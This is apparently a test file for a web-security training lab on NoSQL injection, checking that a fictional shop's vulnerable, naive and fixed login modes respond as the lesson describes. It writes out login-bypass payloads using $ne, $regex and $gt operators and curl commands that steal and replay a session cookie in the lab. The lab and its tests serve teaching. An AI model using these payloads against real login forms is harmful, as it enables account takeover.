import { test } from "node:test";
import assert from "node:assert/strict";
import { ORIGINS, cookiePair, demoFences, getPage, inAttacker, postForm, postJson, readTrace, replayUseCookie } from "./helpers.ts";
import type { PageResult } from "./helpers.ts";

const LESSON = "A03/nosql-injection/login-bypass.md";
const base = (mode: string) => `${ORIGINS.shop}/v/nosqli-login-bypass/${mode}`;
const login = (mode: string) => `${base(mode)}/club/login`;
const WRONG = /Wrong member name or code\./;

/** A successful sign-in: a 303 to the club page with a per-mode, HttpOnly cookie of its own. */
function assertSignedIn(r: PageResult, mode: string): string {
  assert.equal(r.status, 303, r.text);
  assert.equal(r.location, `/v/nosqli-login-bypass/${mode}/club`);
  const raw = r.setCookies.find((c) => c.startsWith("nordvik_club="));
  assert.ok(raw, `a club cookie: ${JSON.stringify(r.setCookies)}`);
  assert.match(raw, new RegExp(`Path=/v/nosqli-login-bypass/${mode}/club(;|$)`, "i"));
  assert.match(raw, /;\s*HttpOnly/i);
  assert.match(raw, /;\s*SameSite=Lax/i);
  assert.match(cookiePair(r), /^nordvik_club=[0-9a-f]{64}$/);
  return cookiePair(r);
}

const clubPage = (mode: string, cookie: string) => getPage(base(mode) + "/club", cookie);

test("every mode signs a real member in with the form and with JSON", async () => {
  for (const mode of ["vulnerable", "naive", "fixed"]) {
    for (const r of [await postForm(login(mode), { member: "erik.lund", code: "4821" }), await postJson(login(mode), { member: "erik.lund", code: "4821" })]) {
      const page = await clubPage(mode, assertSignedIn(r, mode));
      assert.equal(page.status, 200, mode);
      assert.match(page.text, /Welcome back, Erik Lund/, mode);
      assert.match(page.text, /FIKA-20/, mode);
    }
    const wrong = await postForm(login(mode), { member: "erik.lund", code: "0000" });
    assert.equal(wrong.status, 200, mode);
    assert.match(wrong.text, WRONG);
    assert.equal(wrong.setCookies.length, 0);
  }
});

test("the club page needs a session of its own mode, and Sign out ends it", async () => {
  assert.equal((await getPage(`${base("vulnerable")}/club`)).status, 303);
  const cookie = assertSignedIn(await postJson(login("vulnerable"), { member: "erik.lund", code: "4821" }), "vulnerable");
  const elsewhere = await clubPage("fixed", cookie);
  assert.equal(elsewhere.status, 303);
  const out = await postForm(`${base("vulnerable")}/club/logout`, {}, cookie);
  assert.equal(out.status, 303);
  assert.equal((await clubPage("vulnerable", cookie)).status, 303);
});

test("vulnerable: $ne in the code signs in as Anna and shows her vouchers", async () => {
  const r = await postJson(login("vulnerable"), { member: "anna.berg", code: { $ne: null } });
  const page = await clubPage("vulnerable", assertSignedIn(r, "vulnerable"));
  assert.match(page.text, /Welcome back, Anna Berg/);
  assert.match(page.text, /Gold/);
  assert.match(page.text, /WOOL-15/);
  const staff = await postJson(login("vulnerable"), { member: "nordvik.staff", code: { $regex: "^" } });
  assert.match((await clubPage("vulnerable", assertSignedIn(staff, "vulnerable"))).text, /STAFF-40/);
});

test("vulnerable: operators in both fields sign in as Anna Berg, the first name in the member index", async () => {
  const r = await postJson(login("vulnerable"), { member: { $ne: null }, code: { $ne: null } });
  // The query uses the unique member index, where "anna.berg" sorts before "erik.lund".
  const page = await clubPage("vulnerable", assertSignedIn(r, "vulnerable"));
  assert.match(page.text, /Welcome back, Anna Berg/);
  assert.match(page.text, /WOOL-15/);
});

test("vulnerable: the trace shows the filter with the operator", async () => {
  const marker = `m-${Date.now()}`;
  await postJson(login("vulnerable"), { member: marker, code: { $ne: null } });
  const event = await readTrace("nosqli-login-bypass", (e) => e["kind"] === "nosql" && String(e["detail"]).includes(marker));
  assert.match(String(event["detail"]), /^members\.findOne\(/);
  assert.ok(String(event["detail"]).includes('{"$ne":null}'), JSON.stringify(event));
});

test("a form can't send an object: the typed text is just a wrong code", async () => {
  const r = await postForm(login("vulnerable"), { member: "anna.berg", code: '{"$ne": null}' });
  assert.equal(r.status, 200);
  assert.match(r.text, WRONG);
  assert.equal(r.setCookies.length, 0);
  const encoded = await postForm(login("vulnerable"), { member: "anna.berg", code: "%7B%22%24ne%22%3Anull%7D" });
  assert.match(encoded.text, WRONG);
  const form = await fetch(login("vulnerable"));
  const body = await form.text();
  assert.match(body, /name="member"/);
  assert.match(body, /name="code"/);
  assert.match(body, /<form method="post" action="login" class="stack-form" autocomplete="off">/);
});

test("naive: $ne is refused, $gt gets through", async () => {
  for (const body of [{ member: "anna.berg", code: { $ne: null } }, { member: { $ne: null }, code: { $ne: null } }]) {
    const r = await postJson(login("naive"), body);
    assert.equal(r.status, 400);
    assert.match(r.text, /Invalid request\./);
    assert.equal(r.setCookies.length, 0);
  }
  const r = await postJson(login("naive"), { member: "anna.berg", code: { $gt: "" } });
  assert.match((await clubPage("naive", assertSignedIn(r, "naive"))).text, /Welcome back, Anna Berg/);
});

test("fixed: objects are refused, strings are compared with $eq", async () => {
  const bodies = [
    { member: "anna.berg", code: { $ne: null } },
    { member: { $ne: null }, code: { $ne: null } },
    { member: "nordvik.staff", code: { $regex: "^" } },
    { member: "anna.berg", code: { $gt: "" } },
  ];
  for (const body of bodies) {
    const r = await postJson(login("fixed"), body);
    assert.equal(r.status, 400, JSON.stringify(body));
    assert.match(r.text, WRONG);
    assert.equal(r.setCookies.length, 0);
  }
  const marker = `f-${Date.now()}`;
  await postJson(login("fixed"), { member: marker, code: "1" });
  const event = await readTrace("nosqli-login-bypass", (e) => e["kind"] === "nosql" && String(e["detail"]).includes(marker));
  assert.ok(String(event["detail"]).includes('"$eq"'), JSON.stringify(event));
  const ok = await postJson(login("fixed"), { member: "erik.lund", code: "4821" });
  assert.match((await clubPage("fixed", assertSignedIn(ok, "fixed"))).text, /Welcome back, Erik Lund/);
});

const ID = "nosqli-login-bypass";
const STASH = (mode: string) => `/opt/tools/jar-cookie.py ~/${mode}.jar nordvik_club | /opt/tools/use-cookie.py ${ID}/${mode}`;
const POST = (mode: string, body: string) => `curl -s -c ~/${mode}.jar -o /dev/null -w '%{http_code} -> %{redirect_url}\\n' -X POST http://shop:3000/v/${ID}/${mode}/club/login -H 'content-type: application/json' -d '${body}'`;
const NE = '{"member":"anna.berg","code":{"$ne":null}}';
const BOTH = '{"member":{"$ne":null},"code":{"$ne":null}}';
const STAFF = '{"member":"nordvik.staff","code":{"$regex":"^"}}';
const GT = '{"member":"anna.berg","code":{"$gt":""}}';

test("the lesson's fences are the ones these tests replay", async () => {
  assert.deepEqual(await demoFences(LESSON), [
    POST("vulnerable", NE), STASH("vulnerable"), POST("vulnerable", STAFF), STASH("vulnerable"),
    POST("naive", NE), POST("naive", GT), STASH("naive"), POST("fixed", NE),
  ]);
  assert.deepEqual(await demoFences(LESSON, "attacker-web"), Array(3).fill(`phish/use-cookie-${ID}`));
  assert.deepEqual(await demoFences(LESSON, "victim"), ["anna.berg", '{"$ne": null}', "erik.lund", "4821"]);
});

const attacker = async (...lines: string[]) => {
  const r = await inAttacker(lines);
  assert.equal(r.code, 0, r.stderr);
  return r.stdout;
};

test("vulnerable: the stolen Club session lands on Anna's page in the Victim pane, on the cookie's own path", { timeout: 90_000 }, async () => {
  assert.match(await attacker(POST("vulnerable", NE), STASH("vulnerable")), /^303 -> .*\/vulnerable\/club$/m);
  const r = await replayUseCookie(ID, "vulnerable");
  assert.equal(r.status, 303);
  assert.equal(r.location, `${ORIGINS.shop}/v/${ID}/vulnerable/club`);
  assert.match(r.setCookies[0]!, /^nordvik_club=[0-9a-f]{64}; Path=\/v\/nosqli-login-bypass\/vulnerable\/club; HttpOnly; SameSite=Lax$/);
  assert.equal(r.landing.status, 200);
  assert.match(r.landing.text, /Welcome back, Anna Berg/);
  assert.match(r.landing.text, /4 120 points/);
  assert.match(r.landing.text, /WOOL-15/);
});

test("vulnerable: an operator as the member name signs in too (the lesson names it), and the staff session lands with STAFF-40", { timeout: 90_000 }, async () => {
  assert.match(await attacker(POST("vulnerable", BOTH)), /^303 -> .*\/vulnerable\/club$/m);
  assert.match(await attacker(POST("vulnerable", STAFF), STASH("vulnerable")), /^303 -> .*\/vulnerable\/club$/m);
  const r = await replayUseCookie(ID, "vulnerable");
  assert.match(r.landing.text, /STAFF-40/);
});

test("naive: $ne is refused (400, nothing to stash), $gt signs in and its session lands", { timeout: 90_000 }, async () => {
  const refused = await inAttacker([`rm -f ~/naive.jar; ${POST("naive", NE)}; ${STASH("naive")}`]);
  assert.match(refused.stdout, /^400 -> $/m);
  assert.notEqual(refused.code, 0, "no cookie in the jar, so nothing is stashed");
  assert.match(await attacker(POST("naive", GT), STASH("naive")), /^303 -> .*\/naive\/club$/m);
  const r = await replayUseCookie(ID, "naive");
  assert.equal(r.location, `${ORIGINS.shop}/v/${ID}/naive/club`);
  assert.match(r.landing.text, /Welcome back, Anna Berg/);
});

test("fixed: the body is refused with a 400 and the jar stays empty; a real member signs in", { timeout: 90_000 }, async () => {
  const out = await inAttacker([`rm -f ~/fixed.jar; ${POST("fixed", NE)}; ${STASH("fixed")}`]);
  assert.match(out.stdout, /^400 -> $/m);
  assert.notEqual(out.code, 0, "nothing to hand over");
  const ok = await postForm(login("fixed"), { member: "erik.lund", code: "4821" });
  assert.match((await clubPage("fixed", assertSignedIn(ok, "fixed"))).text, /Welcome back, Erik Lund/);
});
